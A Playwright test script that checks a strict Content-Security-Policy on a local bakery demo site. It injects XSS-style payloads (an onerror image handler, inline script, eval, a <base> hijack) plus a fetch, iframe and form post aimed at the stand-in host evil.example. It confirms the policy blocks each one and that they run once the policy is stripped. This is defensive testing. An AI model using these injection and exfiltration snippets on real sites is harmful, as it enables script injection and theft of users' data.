// Real-browser proof that the strict Content-Security-Policy works: (1) the site itself triggers ZERO violations through normal use,
// (2) every injection technique is blocked, (3) with the policy stripped (control) the same injections DO run — so the policy is what stops them.
//   node tests/browser/gen-sites.cjs /tmp/sites && node tests/browser/csp.cjs
const http = require('http'), fs = require('fs'), path = require('path'), assert = require('assert'); const { chromium } = require('./pw.cjs');
const ROOT = '/tmp/sites'; const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.jpg': 'image/jpeg' };
const srv = http.createServer((q, r) => { const p = path.join(ROOT, decodeURIComponent(q.url.split('?')[0])); const f = fs.existsSync(p) && fs.statSync(p).isDirectory() ? path.join(p, 'index.html') : p; if (!fs.existsSync(f)) { r.writeHead(404); return r.end(); } r.writeHead(200, { 'content-type': MIME[path.extname(f)] || 'x' }); fs.createReadStream(f).pipe(r); });
let pass = 0, failed = 0; const t = async (name, fn) => { try { await fn(); pass++; console.log('PASS ', name); } catch (e) { failed++; console.log('FAIL ', name, '\n     ', String(e.stack || e).split('\n').slice(0, 5).join('\n      ')); } };
(async () => {
  await new Promise((r) => srv.listen(8790, r)); const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
  const open = async (stripCsp = false) => { const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 } }); const page = await ctx.newPage(); if (stripCsp) await page.route('**/pro-bakery/', async (route) => { const resp = await route.fetch(); let body = await resp.text(); body = body.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, ''); await route.fulfill({ response: resp, body }); });
    await page.addInitScript(() => { window.__v = []; document.addEventListener('securitypolicyviolation', (e) => window.__v.push(e.effectiveDirective + ' ← ' + (e.blockedURI || e.sample || '').toString().slice(0, 50))); }); const errs = []; page.on('console', (m) => { if (m.type() === 'error' && !/favicon/.test(m.text())) errs.push(m.text().slice(0, 140)); }); page.on('pageerror', (e) => errs.push('PAGE ERROR ' + e.message));
    await page.goto('http://localhost:8790/pro-bakery/'); await page.waitForSelector('#home .slide'); await page.waitForTimeout(400); return { ctx, page, errs }; };
  const attacks = (page, withForm = true) => page.evaluate(async (withForm) => {
    const out = {}; window.__pwned = undefined;
    document.getElementById('app').insertAdjacentHTML('beforeend', '<img src="x" onerror="window.__pwned=\'handler\'">'); await new Promise((r) => setTimeout(r, 300)); out.inlineHandler = window.__pwned === 'handler';
    window.__pwned = undefined; const s = document.createElement('script'); s.textContent = "window.__pwned='inline-script'"; document.body.appendChild(s); await new Promise((r) => setTimeout(r, 200)); out.inlineScript = window.__pwned === 'inline-script';
    window.__pwned = undefined; try { eval("window.__pwned='eval'"); } catch (e) { out.evalError = e.name; } out.eval = window.__pwned === 'eval';
    try { await fetch('https://evil.example/steal?x=1'); out.fetchOk = true; } catch (e) { out.fetchOk = false; }
    const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.appendChild(f); await new Promise((r) => setTimeout(r, 300)); out.iframeLoaded = !!(f.contentWindow && (() => { try { return f.contentWindow.location.href !== 'about:blank'; } catch (e) { return true; } })());
    window.__submitted = false; if (withForm) { const form = document.createElement('form'); form.action = 'https://evil.example/post'; form.method = 'post'; document.body.appendChild(form); form.addEventListener('submit', () => (window.__submitted = true)); form.requestSubmit(); await new Promise((r) => setTimeout(r, 200)); }
    const b = document.createElement('base'); b.href = 'https://evil.example/'; document.head.appendChild(b); await new Promise((r) => setTimeout(r, 100)); out.baseChanged = document.baseURI.startsWith('https://evil.example');
    return out; }, withForm);
  await t('under the policy the site uses NOTHING it forbids: zero violations and zero errors through real use (product sheet, cart, theme, language, track, admin login)', async () => {
    const { ctx, page, errs } = await open(); await page.click('.pc >> nth=0'); await page.waitForSelector('.ov.open .sh'); await page.click('.ov.open [data-act=add]'); await page.keyboard.press('Escape'); await page.waitForTimeout(500); await page.click('[data-act=cart]'); await page.fill('#ck_name', 'Ann Ouma'); await page.fill('#ck_phone', '0700555666'); await page.click('[data-act=place]'); await page.waitForSelector('.ov.open .sh p b'); await page.keyboard.press('Escape'); await page.waitForTimeout(500);
    await page.click('nav [data-act=theme], .na [data-act=theme]'); await page.click('.na [data-act=lang]'); await page.click('footer [data-act=track]'); await page.keyboard.press('Escape'); await page.waitForTimeout(400); await page.goto('http://localhost:8790/pro-bakery/#admin'); await page.reload(); await page.waitForSelector('#pw'); await page.waitForTimeout(300);
    const v = await page.evaluate(() => window.__v); assert.deepEqual(v, [], 'violations: ' + JSON.stringify(v)); assert.deepEqual(errs, [], 'console errors: ' + errs.join(' | ')); const meta = await page.$('meta[http-equiv="Content-Security-Policy"]'); assert.ok(meta, 'the policy is actually in the page'); await ctx.close();
  });
  await t('every injection technique is BLOCKED by the policy: inline handler, inline script, eval, exfiltration fetch, hostile iframe, form post, <base> hijack', async () => {
    const { ctx, page } = await open(); const r = await attacks(page); const v = await page.evaluate(() => window.__v);
    assert.equal(r.inlineHandler, false, 'inline onerror handler RAN'); assert.equal(r.inlineScript, false, 'injected inline script RAN'); assert.equal(r.eval, false, 'eval RAN'); assert.equal(r.evalError, 'EvalError'); assert.equal(r.fetchOk, false, 'fetch to an outside server was allowed');
    assert.equal(r.baseChanged, false, '<base> hijack worked'); assert.equal(await page.evaluate(() => window.__submitted), true, 'the form submit was attempted'); assert.ok(page.url().startsWith('http://localhost:8790/'), 'the page was NOT navigated away by the form post');
    for (const dir of ['script-src-attr', 'script-src-elem', 'script-src', 'connect-src', 'default-src|frame-src', 'form-action', 'base-uri']) assert.ok(v.some((x) => new RegExp('^(' + dir + ')').test(x)), `no "${dir}" violation reported — violations: ${JSON.stringify(v)}`); await ctx.close();
  });
  await t('CONTROL: with the policy removed the very same injections DO run (so it really is the policy that protects the page)', async () => {
    const { ctx, page } = await open(true); assert.equal(await page.$('meta[http-equiv="Content-Security-Policy"]'), null, 'control page has no policy'); const r = await attacks(page, false);
    assert.equal(r.inlineHandler, true, 'control: inline handler should run'); assert.equal(r.inlineScript, true, 'control: inline script should run'); assert.equal(r.eval, true, 'control: eval should run'); assert.equal(r.baseChanged, true, 'control: <base> hijack should work');
    await page.evaluate(() => { const f = document.createElement('form'); f.action = 'https://evil.example/post'; f.method = 'post'; document.body.appendChild(f); setTimeout(() => f.requestSubmit(), 0); }); await page.waitForTimeout(1200);
    assert.ok(!page.url().startsWith('http://localhost:8790/'), 'control: the injected form DID navigate the page to the attacker (' + page.url().slice(0, 40) + ') — the policy prevents exactly this'); await ctx.close();
  });
  await browser.close(); srv.close(); console.log(`\n${pass} passed, ${failed} failed`); process.exit(failed ? 1 : 0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
